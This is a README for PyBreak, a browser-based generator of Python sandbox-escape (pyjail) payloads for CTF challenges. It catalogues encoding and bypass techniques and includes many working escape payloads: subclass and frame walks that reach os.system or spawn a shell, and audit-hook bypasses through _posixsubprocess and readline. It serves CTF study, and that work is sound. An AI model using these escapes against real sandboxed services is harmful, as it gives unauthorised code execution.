# PyBreak

> Browser-only pyjail payload generator. Zero backend, zero execution — pure string construction.

PyBreak is a client-side tool that takes intended Python code and a set of jail restrictions, then generates multiple payload variants that bypass those restrictions. It combines **one-shot generators** (encoding, bypass, composite, advanced) with a **Typhon-style recursive gadget chain finder** (125+ gadgets across 7 categories).

Inspired by [Typhon Breaker](https://github.com/LamentXU123/Typhon), [PyJailBreaker](https://github.com/jailctf/pyjailbreaker), and [Parselmouth](https://github.com/Macr0phag3/parselmouth).

**Live demo:** [yuzu-octopus.github.io/PyBreak](https://yuzu-octopus.github.io/PyBreak)

---

## Table of Contents

- [Architecture](#architecture)
- [Payload Generation Pipeline](#payload-generation-pipeline)
- [Technique Reference](#technique-reference)
  - [Encoding Techniques](#encoding-techniques)
  - [Bypass Techniques](#bypass-techniques)
  - [Composite Techniques](#composite-techniques)
  - [Advanced Techniques](#advanced-techniques)
- [CTF Challenge Solutions Index](#ctf-challenge-solutions-index)
- [Limitation Handling](#limitation-handling)
- [Generator Interface](#generator-interface)
- [Adding a New Technique](#adding-a-new-technique)
- [References](#references)

---

## Architecture

PyBreak runs entirely in the browser. Payload generation is done via TypeScript string manipulation — no `eval()`, no `new Function()`, no server calls.

```
┌─────────────┐     ┌──────────────────────────────────┐     ┌──────────────┐
│  Code Input │────▶│  Payload Engine                   │────▶│  Results     │
│  + Limits   │     │  ├── generators[] (one-shot)     │     │  Cards       │
│  + Settings │     │  └── findGadgetChain() (recursive)│     │  + Filter    │
└─────────────┘     └──────────────────────────────────┘     └──────────────┘
```

### File Layout

```
src/
├── payloads/              # One-shot payload generators
│   ├── index.ts           # Aggregates generators + runs finder
│   ├── encoding/          # Encoding techniques (base64, hex, ...)
│   ├── bypass/            # Restriction bypass techniques
│   ├── composite/         # Combined restriction techniques
│   ├── advanced/          # CTF-specific patterns
│   └── finder/            # Typhon-style gadget chain finder
│       ├── index.ts       # findGadgetChain() entry point
│       ├── registry.ts    # GadgetRegistry with version filtering
│       ├── resolver.ts    # Recursive chain resolver + scoring
│       ├── techniqueApplier.ts  # Bypass/encoding technique transforms
│       ├── types.ts       # Gadget, ChainResult, Technique interfaces
│       └── gadgets/       # 125+ gadgets in 7 categories
│           ├── root.ts    # Primitive literals
│           ├── class.ts   # Class access patterns
│           ├── builtins.ts # Builtins recovery (subclass walks, frames)
│           ├── import.ts  # Module import paths
│           ├── execute.ts # RCE execution gadgets
│           ├── file.ts    # File read gadgets
│           └── shell.ts   # Shell access gadgets
├── types/index.ts         # TypeScript interfaces
├── context/               # AppContext state management
├── components/            # React UI components (Sidebar + 2-pane)
├── hooks/                 # Custom React hooks
└── theme/                 # Dracula theme
```

### State Flow

```
User input (code + limitations + finder settings)
        │
        ▼
GenerateButton onClick
        │
        ▼
Payload Engine (generateAll)
        │
        ├── One-shot generators (20)
        │   └── Each: (code, limitations) → PayloadResult | null
        │
        ├── Gadget chain finder (best-effort)
        │   └── findGadgetChain(code, limitations, settings) → ChainResult[]
        │       ├── Recursive resolve: goal → dep → ... → primitive
        │       ├── Apply technique diversity (9 transforms)
        │       └── Score + dedup + sort
        │
        ▼
Filter (maxLength, allowedChars, keywordBlacklist)
        │
        ▼
Deduplicate + sort (shortest first)
        │
        ▼
setResults(PayloadResult[])
        │
        ▼
OutputPanel renders PayloadCards (filterable by technique name)
```

---

## Payload Generation Pipeline

### Generator Signature

Every generator is a function matching this signature:

```ts
type PayloadGenerator = (code: string, limitations: LimitationState) => PayloadResult | null;
```

- Returns `PayloadResult` with `payload` (generated code string) and `technique` (human-readable name).
- Returns `null` when the limitations make this technique impossible.

### The Engine (`src/payloads/index.ts`)

The engine runs both subsystems and merges results:

1. **One-shot generators** — iterate all 20 generators (encoding/bypass/composite/advanced), collect non-null results.
2. **Gadget chain finder** — run `findGadgetChain()` with finder settings (best-effort, try/catch).
3. **Filter by `maxLength`** — discard payloads exceeding the limit.
4. **Filter by `allowedChars`** — discard payloads containing disallowed characters.
5. **Filter by `keywordBlacklist`** — discard payloads containing blacklisted substrings.
6. **Deduplicate** — if two generators produce identical payloads, keep only one.
7. **Sort** — shortest payloads first (most constrained → best).
8. **Return** — the merged array of `PayloadResult` (generator results + technique-diversified chains).

Each generator/chain only checks the limitations it cares about. The engine applies global filters across both subsystems.

---

## Gadget Chain Finder

PyBreak includes a Typhon-style recursive gadget chain finder that discovers Python jail escape chains automatically. When a jail blocks direct `exec()`, the finder recursively resolves dependency graphs to build chains like:

```python
().__class__.__bases__[0].__subclasses__()[133].__init__.__globals__['__builtins__']['exec']("print(1+1)")
```

### Architecture

```
   ┌──────────────┐
   │  Goal Type   │  e.g. 'execute', 'file_read', 'shell'
   └──────┬───────┘
          │
          ▼
   ┌────────────────┐
   │  GadgetRegistry │── 125+ gadgets in 7 categories
   └──────┬─────────┘
          │ filter by Python version (3.9–3.13)
          ▼
   ┌────────────────┐
   │  ChainResolver  │── recursive depth-first resolution
   │                 │── cartesian product of dep variants
   │                 │── score: length×10000 + depCount×100 + priority
   └──────┬─────────┘
          │
          ▼
   ┌───────────────────────┐
   │  Technique Applier    │── 9 transforms applied to each chain
   │  TabReplace, ChrJoin, │── produces: "Base64 + Gadget Chain: ..."
   │  BracketEscape, ...   │
   └──────┬───────────────┘
          │
          ▼
   sort + dedup + merge with generators → filter → output
```

### Gadget Categories (125+)

| Category | Count | Goal Types | Examples |
|----------|-------|------------|----------|
| Root | 12 | `primitive`, `class_obj`, `type_obj` | `()`, `''`, `[]`, `0`, `True` |
| Class | 16 | `class_obj`, `type_obj` | `__class__`, `__bases__`, `__mro__`, `__objclass__` |
| Builtins | 26 | `builtins` | `gi_frame.f_builtins`, `id.__self__.__dict__`, subclass walks |
| Import | 25 | `class_obj`, `builtins`, `os_module`, `sys_module`, ... | dict-syntax and attribute-syntax imports |
| Execute | 22 | `execute` | `exec()`, `eval()`, `compile()`, via os/subprocess/inline |
| File Read | 11 | `file_read` | `open().read()`, `os.system('cat ...')`, audit bypass |
| Shell | 13 | `shell` | `os.system/Popen`, `subprocess.call/Popen`, `pty.spawn` |

### Algorithm

1. **Collect candidates** for the target goal type (e.g., `'execute'`)
2. **Filter** by active limitations (gadget's `check()` function) and Python version (`minPython`/`maxPython`)
3. **Recursively resolve** each dependency — if a gadget requires `builtins`, find gadgets that produce `builtins`
4. **Cartesian product** — all valid dependency combinations produce chain variants
5. **Score** — `payloadLength × 10000 + depCount × 100 + gadgetPriority` (lower is better)
6. **Technique diversity** — apply bypass transforms (TabReplace, ChrJoin, BracketEscape, DotEscape, Fullwidth, BoolArith, KwSplit) and encoding wraps (Base64, Hex) to produce additional variants
7. **Merge** with one-shot generator results, dedup by payload string, sort by length

### Configuration

| Setting | Range | Default | Description |
|---------|-------|---------|-------------|
| Depth | 1–10 | 5 | Max recursion depth for dependency resolution |
| Max Results | 1–50 | 5 | Max chains returned |
| Python Version | 3.9–3.13 | 3.11 | Filters gadgets by version compatibility |

Configurable via the sidebar "Finder Settings" panel.

### References

- **[Typhon Breaker](https://github.com/LamentXU123/Typhon)** — Original 3-stage pipeline: tag scope → try bypasses → build payload. PyBreak's finder follows the same path+technique pattern but uses a recursive resolver instead of iterative combinatorial application.
- **[PyJailBreaker](https://github.com/jailctf/pyjailbreaker)** — Dependency-graph-driven generator. Gadgets declare sub-gadget dependencies; traverser finds minimal chains. Same conceptual foundation as PyBreak's resolver.
- **[jiegec/ctf-writeups](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md)** — Subclass index values per Python version, gadget chain patterns.
- **[Pepsipu's Albatross](https://blog.pepsipu.com/posts/albatross-redpwnctf)** — Understanding `__subclasses__()` indexing and class hierarchy walking.

---

## Technique Reference

This section documents every payload technique PyBreak can generate. Sources and prior art are referenced inline.

### Encoding Techniques

These transform the user's code through an encoding layer that the Python jail must reverse. Useful when the jail blocks certain characters or patterns in the raw input.

#### 1. Base64 Encode

Wraps the user's code in `base64.b64decode(...).decode()`:

```python
exec(base64.b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ3dob2FtaScp').decode())
```

Recovering `base64` in a jail requires finding it in the builtins chain via `().__class__.__bases__[0].__subclasses__()`.

**Bypasses:** keyword blacklist, noQuotes (if the base64 string is constructed via `chr()`).
**Tradeoffs:** +50-100% length overhead. Requires `base64` module (stdlib). `exec()` wrapper may be blocked.

**Prior art:** Typhon uses full-code base64 encoding as a fallback bypass. Parselmouth has `by_decode` variants.

---

#### 2. Hex Encode

Wraps code in `bytes.fromhex(...).decode()`:

```python
exec(bytes.fromhex('5f5f696d706f72745f5f28276f7327292e73797374656d2827686f616d692729').decode())
```

**Bypasses:** noQuotes, keyword blacklist.
**Tradeoffs:** 2× fixed expansion, less compact than base64.

---

#### 3. Unicode Escape

Replaces characters with `\uXXXX` sequences, leveraging Python's unicode literal parsing:

```python
exec('\u0065\u0076\u0061\u006c(\u0027...\u0027)')
```

**Bypasses:** keyword blacklist (letters are encoded as unicode escapes). Some jails don't handle unicode literals.
**Tradeoffs:** 6 chars per ASCII char. Python 3 only.

---

### Bypass Techniques

These rewrite specific language constructs to avoid banned tokens while preserving semantics. Techniques aggregated from Typhon, PyJailBreaker, Parselmouth, and CTF writeups.

#### 4. No-Spaces Bypass

**Category:** Whitespace Bypass

Replaces spaces with alternative whitespace or removes them where Python tolerates it:

```python
# Original
exec('import os')
# Tab instead of space
exec(\t'import os')
# Remove space after function name (valid Python)
exec('import os')
```

**Python's whitespace tolerance:** Tabs (`\t`), form feeds (`\f`), vertical tabs (`\x0b`), and carriage returns (`\r`) are all valid whitespace. Many jails only check for `\x20`.

**Also handles:** semicolons → newlines, `exec('...')` → `eval('...')`.

---

#### 5. No-Quotes Bypass

**Category:** Character Restriction Bypass

Constructs strings without using `'` or `"` quote characters.

**Method A — `chr()` concatenation:**
```python
chr(101)+chr(120)+chr(101)+chr(99)+chr(40)+chr(34)+...
```
Most general approach. Each character is a `chr()` call with its ordinal.

**Method B — `bytes().decode()`:**
```python
bytes([65, 66, 67]).decode()  # → 'ABC'
```

**Method C — Keyword argument trick (PyJailBreaker's `strless__kwargs`, Parselmouth's `by_dict`):**
```python
[*(lambda**k:k)(EXEC=1)][0]  # → 'EXEC'
```
Only works for identifiers. Each keyword argument's name becomes a string.

**Method D — Format string with `chr` (Parselmouth's `by_char_format`):**
```python
f"{65:c}{66:c}{67:c}"  # → 'ABC'
```

**Method E — Docstring extraction (Parselmouth's `by_doc_index`):**
```python
id.__doc__[95] + id.__doc__[95] + id.__doc__[105] + ...  # → '__import__'
```
Scans ALL available builtins' `__doc__` strings for character positions. Precomputed candidate list.

**Bypasses:** noQuotes, noDots (can combine with dot bypass).

---

#### 6. No-Brackets Bypass

**Category:** Syntax Restriction Bypass

**Method A — `.get()`:**
```python
d.get('key')
```

**Method B — `__getitem__` method (Parselmouth's `by_getitem_attr`):**
```python
d.__getitem__('key')
```

**Method C — Generator/iter unpacking:**
```python
next(iter(list))
```

**Method D — Tuple unpacking:**
```python
(a, *_) = list; a
```

**Bypasses:** noBrackets.

---

#### 7. No-Dots Bypass

**Category:** Syntax Restriction Bypass

**Method A — `getattr()` (Parselmouth's `by_getattr`):**
```python
getattr(obj, 'attr')
```

**Method B — `vars()` / `__dict__` access (Parselmouth's `by_vars`, `by_dict_attr`):**
```python
vars(str)['find']
str.__dict__['find']
```

**Method C — `__getattribute__` lambda wrapper (from jailCTF 2025 "one"):**
```python
G := lambda x,*y: x.__getattribute__(*y)
G(obj, 'attr')
```
Uses a single `.` in the entire payload — the rest goes through the lambda.

**Bypasses:** noDots.

---

#### 8. No-Letters Bypass

**Category:** Character Restriction Bypass

**Method A — Octal escapes in strings:**
```python
'\150\145\154\154\157'  # → 'hello'
```

**Method B — `chr()` loop:**
```python
''.join(chr(i) for i in [104, 101, 108, 108, 111])
```

**Method C — Unicode fullwidth/italic substitution (NFKC normalization):**
```python
𝘣𝘳𝘦𝘢𝘬𝘱𝘰𝘪𝘯𝘵()     # mathematical italic → breakpoint()
```
Python NFKC-normalizes identifiers before parsing. Fullwidth `Ｕ+FF41-FF5A` and mathematical alphanumeric `U+1D400-1D7FF` blocks normalize to ASCII. (Source: [bluehens writeup](https://halb.it/posts/bluehens-pyjail/))

**Bypasses:** noLetters.

---

#### 9. No-Digits Bypass

**Category:** Character Restriction Bypass

Constructs numeric values without digit characters:

```python
0 = -([]<[])               # False, also: len(())
1 = -~([]<[])              # True, also: [[]] > []
2 = True + True            # or: -~-~([]<[])
N = -~(... repeated ...)   # or: bitshift: 1 << N
```

**Expression-based values:** `ord('\n')` gives 10 without digits.

**Bypasses:** noDigits.

---

#### 10. Keyword Blacklist Bypass

**Category:** Pattern Restriction Bypass

**String splitting:**
```python
__import__('o' + 's')
```

**String reversal:**
```python
'so'[::-1]  # → 'os'
```

**`chr()` construction:**
```python
chr(111) + chr(115)  # → 'os'
```

**Unicode homoglyphs (NFKC normalization):**
```python
_＿import_＿      # fullwidth underscore (U+FF3F) normalizes to _
𝗼𝘀              # mathematical bold italic → 'os'
eⅺt             # Roman numeral 11 (U+217A) → 'exit' (also shortens!)
```

NFKC normalization (PEP 672) converts many Unicode glyphs to ASCII equivalents before parsing. The Roman numeral `ⅺ` decomposes to `xi`, turning `eⅺt` into `exit` (4→3 chars). See [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/) and [Parselmouth's `by_ligature`](https://github.com/Macr0phag3/parselmouth).

**NFKC shortener reference:**
```
exit   → eⅺt      (4→3)
filter → ﬁlter   (6→5)
float  → ﬂoat    (5→4)
list   → liﬅ     (4→3)
str    → ﬅr      (3→2)
ascii  → ascⅱ    (5→4)
isinstance → isinﬅance (10→9)
```

**Entire-code encoding:** Base64/hex encode the intended code so dangerous keywords never appear:
```python
exec(base64.b64decode('aW1wb3J0IG9z').decode())
```

**Bypasses:** keywordBlacklist.

---

### Composite Techniques

These combine multiple bypasses for jails with overlapping restrictions.

#### 11. Full No-Quotes + No-Dots Composite

Every string is `chr()` constructed. Every attribute access is `getattr()`. Zero `'`, `"`, or `.`:

```python
getattr(__import__(chr(111)+chr(115)),
  chr(115)+chr(121)+chr(115)+chr(116)+chr(101)+chr(109))(
    chr(119)+chr(104)+chr(111)+chr(97)+chr(109)+chr(105))
```

**Chain:** quotes→chr(), dots→getattr().

---

#### 12. Subclass Chain RCE

The classic Python jail escape via object inheritance chain:

```python
().__class__.__mro__[1].__subclasses__()
```

Then iterate to find modules with dangerous functions:

```python
[c for c in ().__class__.__mro__[1].__subclasses__()
 if 'wrap_close' in c.__name__][0].__init__.__globals__['system']('whoami')
```

This is the "intended code" the user types. PyBreak's encoding/ bypass techniques wrap it.

---

#### 13. Generator Frame Builtins Recovery

Recover `__builtins__` without `__subclasses__()` by walking generator frames:

```python
(a for a in ()).gi_frame.f_builtins
```

**Why it matters:** Some jails block `__subclasses__` by name. This technique bypasses those restrictions entirely. (Source: [DummyKitty's blog](https://dummykitty.github.io/posts/pyjail-bypass-11-%E5%88%A9%E7%94%A8%E7%94%9F%E6%88%90%E5%99%A8%E6%A0%88/))

---

### Advanced Techniques

These are deeper techniques needed for complex jails (AST sandboxes, audit hooks, extreme character restrictions).

#### 14. `__class_getitem__` Call Bypass

When parentheses are banned, override `__class_getitem__` and use subscript syntax:

```python
class X:
    __class_getitem__ = staticmethod(exec)
X['__import__("os").system("sh")']
```

Also works with existing classes: `help.__class__.__getitem__ = __import__; help['os']`. (Source: [jiegec/ctf-writeups](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 15. `f"{license}"` Format-String Trigger

When `__repr__` triggers a set private attribute, bypasses both paren and AST call bans:

```python
[builtins:=safe_import.__globals__["__builtins__"],
 breakpoint:=builtins.breakpoint,
 license:=builtins.license,
 [f"{license}" for license._Printer__setup in [breakpoint]]]
```

`license._Printer__setup = breakpoint` is an f-string assignment (not `ast.Call`). `f"{license}"` triggers `__repr__` → `__setup()` → calls `breakpoint()` → enters pdb. (Source: [UIUCTF 2024 Astea](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 16. Decorator Call Bypass

When parentheses are banned, decorators provide function invocation:

```python
@exec
@input
class X: pass
```

This calls `input()` first, then `exec()` on the result — all without a single `()`. (Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

---

#### 17. Running-Frame Builtins Recovery

Parselmouth's `by_running_frame` — creates a running generator during list comprehension, walks `f_back` to the **caller's frame**, reads `f_builtins`:

```python
[[*a[0]].pop() for a in [[]]
 if [a.append((i.gi_frame.f_back for i in a))]][0].f_back.f_builtins['__import__']
```

(Source: [Parselmouth `bypass_tools.py:511`](https://github.com/Macr0phag3/parselmouth))

---

#### 18. Generator Frame Escape

Escapes the `exec()` sandbox by walking the generator's frame chain to reach the outer (pre-sandbox) scope:

```python
q = (q.gi_frame.f_back.f_back.f_globals for _ in [1])
g = [*q][0]
flag = g['flag']
```

The generator is lazily evaluated — `q` isn't defined until after the generator exists, but it's only executed during `[*q]`, at which point `q` is bound. `f_back.f_back` climbs: generator frame → `exec()` frame → global module frame. (Source: [DummyKitty - CISCN 2024 mossfern](https://dummykitty.github.io/posts/pyjail-bypass-11-%E5%88%A9%E7%94%A8%E7%94%9F%E6%88%90%E5%99%A8%E6%A0%88/))

---

#### 19. Walrus Operator for AST Bypass

When `ast.Assign` is blocked (every `=` turns into `Constant(0)`), walrus operator `:=` is an expression, not a statement — bypasses AST visitors:

```python
[a:=1, b:=2, c:=a+b]
```

(Source: [UIUCTF 2024 Astea](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 20. `__init_subclass__` Call Bypass

Another paren-free call technique — `__init_subclass__` is called when a class inherits:

```python
class Base:
    def __init_subclass__(cls, **k):
        __import__('os').system('sh')
class Evil(Base): pass
```

(Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

---

#### 21. `match`/`case` Attribute Extraction

Python 3.10's structural pattern matching can extract attributes without `.` or `getattr`:

```python
match obj:
    case type(__builtins__=b): ...
```

(Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

---

#### 22. Audit Hook Bypass Techniques

**`readline.read_history_file` bypass** (CPython #115322):
```python
import readline
readline.read_history_file("/flag.txt")
print(readline.get_history_item(1))
```
`readline.read_history_file` doesn't raise `open` audit events. (Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/))

**`_posixsubprocess.fork_exec` bypass:**
```python
_posixsubprocess.fork_exec(
    ["/bin/sh", "-c", "cat /flag.txt"],
    [b"/bin/sh"], True, (), None, None,
    -1, -1, -1, -1, -1, -1,
    errpipe_read, errpipe_write,
    False, False, None, None, None, -1, None
)
```
Bypasses audit hooks that monitor `subprocess` and `os.system` because `_posixsubprocess` is a private C extension (PEP 578 doesn't audit it). (Source: [Shirajuki Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/) and [PyJailBreaker `get_shell.py`](https://github.com/jailctf/pyjailbreaker))

**`multiprocessing.util.spawnv_passfds` bypass:**
```python
multiprocessing.util.spawnv_passfds(
    b"/bin/sh", ["/bin/sh", "-c", "cat /flag.txt"], []
)
```

**`numpy.load` pickle escape:**
```python
numpy.savetxt("/tmp/exp", [pickle_bytes], fmt='%s', encoding="latin-1")
numpy.load("/tmp/exp", allow_pickle=True)
```

---

#### 23. `help()` Module Loading Technique

The `help()` function loads modules on demand. You can type `pdb` inside `help()` and `pdb` gets loaded into `sys.modules` — then you can access it via the subclass chain:

```python
().__class__.__base__.__subclasses__()[158]()()   # opens help()
# In help pager: type 'pdb' → pdb loaded into sys.modules
# Then:
"".__class__.__base__.__subclasses__()[155].close.__globals__
    ["sys"].modules["pdb"].set_trace()
```

(Source: [SECCON CTF 2024 1linepyjail](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 24. Single-Dot Escape (jailCTF 2025 "one")

When exactly one `.` is allowed, wrap `__getattribute__` in a lambda:

```python
[G:=(lambda x,*y: x.__getattribute__(*y)),
 A:=G((),'__setattr__'),
 B:=G(A,'__objclass__'),
 C:=G(B,B,'__subclasses__')()[158],
 D:=G(C,C,'__init__'),
 E:=G(D,'__builtins__'),
 F:=E["__import__"]("os"),
 G(F,"system")("sh")]
```

(Source: [jiegec - jailCTF 2025 one](https://jia.je/ctf-writeups/misc/pyjail/jailctf-2025-one.html))

---

#### 25. Prime-Length Words (jailCTF 2025 "primal")

When every word must have prime length and `eta` is banned:

```python
().__reduce_ex__('aa'.__len__())[False].__globals__[
 '\x5f\x5f\x62\x75\x69\x6c\x74\x69\x6e\x73\x5f\x5f'][
 '\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f']('os').execl(
 '/bin/sh','sh','\x2d\x63','cat *\x66*')
```

| Requirement | Solution |
|---|---|
| No `eta` | `__reduce_ex__` avoids it; `obj[name]` not `getattr` |
| Prime word lengths | `__reduce_ex__` = 13 (prime), `'aa'.__len__()` = 13 (value=2) |
| Prime-length strings | `\x5f\x5f` = 3 chars (prime) instead of `__` = 2 (not prime) |

(Source: [jiegec - jailCTF 2025 primal](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md))

---

#### 26. `.,(+)` ≤ 1 Escape (SECCON excepython / hxp 39C3)

When each of `.`, `,`, `(`, `+` can appear at most once per line:

Use exception objects to persist state between `eval` calls. `KeyError` stores the lambda in `ex.args[0]`, built incrementally across lines:

```python
1/0   # → ZeroDivisionError stored in ex
"{0\x2e__class__\x2e__mro__[4]\x2e__subclasses__\x2epouet}".format(ex)
# \x2e replaces '.' inside format string → attribute chain
[[ex := ex.obj()[167]] for i in '12']
```

Alternative: list comprehension state machine (one line, zero exceptions):

```python
[[ex := [[]] if step == "a"
  else ex + [x] if step in ("b","e","i","o","r","v")
  else [ex[0].__getattribute__, *ex[1:]] if ...
  ...
  for x in [attr_name]] for step in "abcdefghijklmnopqrstuvw"]
```

(Source: [jiegec - SECCON 2025 excepython](https://jia.je/ctf-writeups/2025-12-13-seccon-ctf-2025-quals/excepython.html) and [hxp 39C3](https://jia.je/ctf-writeups/misc/pyjail/hxp-39c3-ctf-sponsored.html))

---

## CTF Challenge Solutions Index

Reference index of real CTF pyjail challenges, their restrictions, and the core technique that solved them.

| CTF | Year | Restrictions | Core Technique |
|-----|------|-------------|----------------|
| SECCON 1linepyjail | 2024 | No `()` args, 100 chars, no builtins | `help()` → pdb → `sys.modules` |
| SECCON excepython | 2025 | `.,(+)` ≤ 1/line, no builtins | Exception persistence + `\x2e` format string |
| hxp 39C3 sponsored | 2025 | `.,(+)` ≤ 1, no builtins, no loop | List comp state machine |
| jailCTF impossible | 2025 | Only `a-z_:.[]` | `__class_getitem__` + `__getattr__` override |
| jailCTF one | 2025 | Exactly one `.`, no builtins | Lambda `__getattribute__` wrapper |
| jailCTF primal | 2025 | No `eta`, prime word lengths, no builtins | `__reduce_ex__` + `\xXX` prime-length escapes |
| CrewCTF pyfuck | 2025 | Only `a-z()+`, ≤12 `+`, 340 chars | Atomic value construction from 14 builtins |
| UIUCTF Astea | 2024 | AST Call/Import/Assign/BinOp replaced | Walrus + `f"{license}"` format-string trigger |
| jailCTF filterd | 2024 | Length ≤ 14, blacklisted builtins | `exec(input())` in 14 chars |
| jailCTF no-nonsense | 2024 | No `([=])`, AST filter, no newlines | `@decorator` call bypass, `\r` for newlines |
| UofTCTF Jail Zero | 2024 | No letters, no digits, no `__`, no builtins | Fullwidth Unicode + boolean math |
| TCP1P typically not a revenge | 2024 | No parens, spaces, digits, builtins, sys | `__class_getitem__` + Helper docstring strings |
| Hack.lu FÄNGELSE | 2025 | Length ≤ 5 per input | `ⅺ` Unicode shorten, `len` override |
| SECCON 14 Final inc | 2025 | Strictly increasing word lengths | Hex literal padding + string slice |
| idekCTF crator | 2024 | Whitelist + ReadOnlyBuiltins dict | `open.__closure__[0].cell_contents` / UAF |
| vsCTF llama-jail-revenge | 2024 | No `_`, `frame`, `class`, `byte` | `__enter__`/`__exit__` capture Exception |

(Source: [jiegec/ctf-writeups](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md), [salvatore-abello/pyjail](https://github.com/salvatore-abello/pyjail), [jailctf/pyjail-collection](https://github.com/jailctf/pyjail-collection))

---

## Limitation Handling

### Character-Level

| Flag | What it bans | Typical bypass |
|------|-------------|----------------|
| `noSpaces` | ` ` (space) | `\t`, `\f`, `\r`, `exec()` without spaces |
| `noQuotes` | `'` and `"` | `chr()`, `bytes().decode()`, kwargs keyword trick, docstring extraction |
| `noBrackets` | `[` and `]` | `dict.get()`, `getattr()`, `__getitem__` method |
| `noDots` | `.` | `getattr()`, `__getattribute__()`, lambda wrapper |
| `noLetters` | `a-z`, `A-Z` | Octal/hex escapes, `chr()` loops, Unicode fullwidth/italic NFKC |
| `noDigits` | `0-9` | Bool arithmetic, `len()` tricks, `ord()` of control chars |

### Pattern-Level

| Field | Type | Purpose |
|-------|------|---------|
| `keywordBlacklist` | `string[]` | Block specific words like `import`, `eval`, `os` |
| `allowedChars` | `string` | Whitelist — only these characters are permitted |
| `maxLength` | `number` | Maximum payload length (0 = unlimited) |
| `custom` | `string` | Free-text constraint description (for reference) |

---

## Generator Interface

```ts
export interface PayloadGenerator {
  name: string;
  description: string;
  generate: (code: string, limitations: LimitationState) => PayloadResult | null;
}

export const generators: PayloadGenerator[] = [
  encodingBase64,
  encodingHex,
  encodingUnicodeEscape,
  bypassNoSpaces,
  bypassNoQuotes,
  bypassNoBrackets,
  bypassNoDots,
  bypassNoLetters,
  bypassNoDigits,
  bypassKeywordBlacklist,
  compositeNoQuotesNoDots,
  // ...
];
```

### Generator Contract

1. **Input:** The raw `intendedCode` string and the full `LimitationState` object.
2. **Quick rejection:** If the limitation is incompatible with this technique, return `null` immediately.
3. **Generation:** Produce the payload string.
4. **Length check:** If `maxLength > 0` and payload exceeds it, return `null`.
5. **Return:** `{ payload: string, technique: string }`.

The engine (not the generator) handles global filtering — keyword blacklist, allowed chars, dedup, sorting.

---

## Adding a New Technique

1. Create a file in `src/payloads/` under the appropriate subdirectory:
   - `encoding/` — encoding-based obfuscation
   - `bypass/` — syntax/character bypass
   - `composite/` — combined techniques

2. Export a `PayloadGenerator` object:

```ts
// src/payloads/bypass/myTechnique.ts
import type { LimitationState, PayloadResult } from '../../types';
import type { PayloadGenerator } from '../index';

function generate(code: string, limitations: LimitationState): PayloadResult | null {
  if (limitations.noSomething) return null;
  const payload = transform(code);
  if (limitations.maxLength > 0 && payload.length > limitations.maxLength) return null;
  return { payload, technique: 'My Technique' };
}

export const myTechnique: PayloadGenerator = { name: 'myTechnique', description: '...', generate };
```

3. Register it in `src/payloads/index.ts`:

```ts
import { myTechnique } from './bypass/myTechnique';
export const generators: PayloadGenerator[] = [
  // ... existing generators
  myTechnique,
];
```

4. Run verification:

```bash
bun run typecheck && bun run lint && bun run build
```

---

## References

### Similar Projects

- **[Typhon Breaker](https://github.com/LamentXU123/Typhon)** — 337 stars. Comprehensive pyjail solver with 3-stage pipeline (tag scope → try bypasses → build payload), 15+ bypass transformations, hundreds of gadgets, local execution verification, WebUI. Uses recursive combinatorial bypass application up to configurable depth. [CN-SEC writeup](https://cn-sec.com/archives/4496278.html), [Blog post](https://www.cnblogs.com/LAMENTXU/articles/19101758).
- **[PyJailBreaker](https://github.com/jailctf/pyjailbreaker)** — 142 stars. Dependency-graph-driven pyjail payload generator with AST-level converter system. Gadgets declare sub-gadget dependencies, traverser finds minimal chains satisfying all constraints. Features `@register_converter` for type-based restriction handling.
- **[Parselmouth](https://github.com/Macr0phag3/parselmouth)** — 99 stars. Automated AST-level bypass framework extending `ast._Unparser`. 6 bypass classes with 30+ `by_*` methods including unique techniques (running-frame builtins, doc-index strings, NFKC ligature substitution, expression solver arithmetic, dict keyword-name extraction). Features min-length/min-set optimization, cache system, remote oracle support.

### Other Tools

- **[AutoJail](https://github.com/martcl/autojail)** (6 stars) — Simple blacklist/whitelist string generator.
- **[PyJailBreak](https://github.com/SecHack365-Fans/PyJailBreak)** (8 stars) — Black-box automated vulnerability scanning tool for Python servers with TypeScript frontend.

### Technique Collections

- **[jiegec/ctf-writeups](https://github.com/jiegec/ctf-writeups/blob/master/docs/misc/pyjail.md)** — Comprehensive pyjail techniques document with 30+ CTF challenge solutions, Quick Reference Cheatsheet covering all major bypass categories. Also hosted at [jia.je](https://jia.je/ctf-writeups/misc/pyjail.html).
- **[jailctf/pyjail-collection](https://github.com/jailctf/pyjail-collection)** (64 stars) — Curated collection of 60+ CTF pyjail challenges with descriptions and solution notes.
- **[salvatore-abello/pyjail](https://github.com/salvatore-abello/pyjail)** (28 stars) — 30+ curated pyjail challenges with difficulty ratings.
- **[Shirajuki Pyjail Cheatsheet](https://shirajuki.js.org/blog/pyjail-cheatsheet/)** — Modern comprehensive cheatsheet covering audit hook bypass, stable payloads, every shell method, f-string/codec escapes, and CTF solutions.
- **[yaklang/hack-skills sandbox-escape-techniques](https://github.com/yaklang/hack-skills/blob/main/skills/sandbox-escape-techniques/SKILL.md)** (329 stars) — Sandbox escape decision tree and full methodology across Python, seccomp, chroot, Docker, and browser sandboxes.
- **[DummyKitty's pyjail blog](https://dummykitty.github.io/tags/pyjail/)** — Generator frame escape deep dive (CISCN 2024 mossfern), TFCCTF 2025 Πjail syscall bypass, and more.

### CTF Writeups

- **[SECCON 2024 Quals 1linepyjail](https://github.com/maple3142/My-CTF-Challenges/tree/master/ImaginaryCTF%202024/calc)** — `help()` → pdb module loading technique.
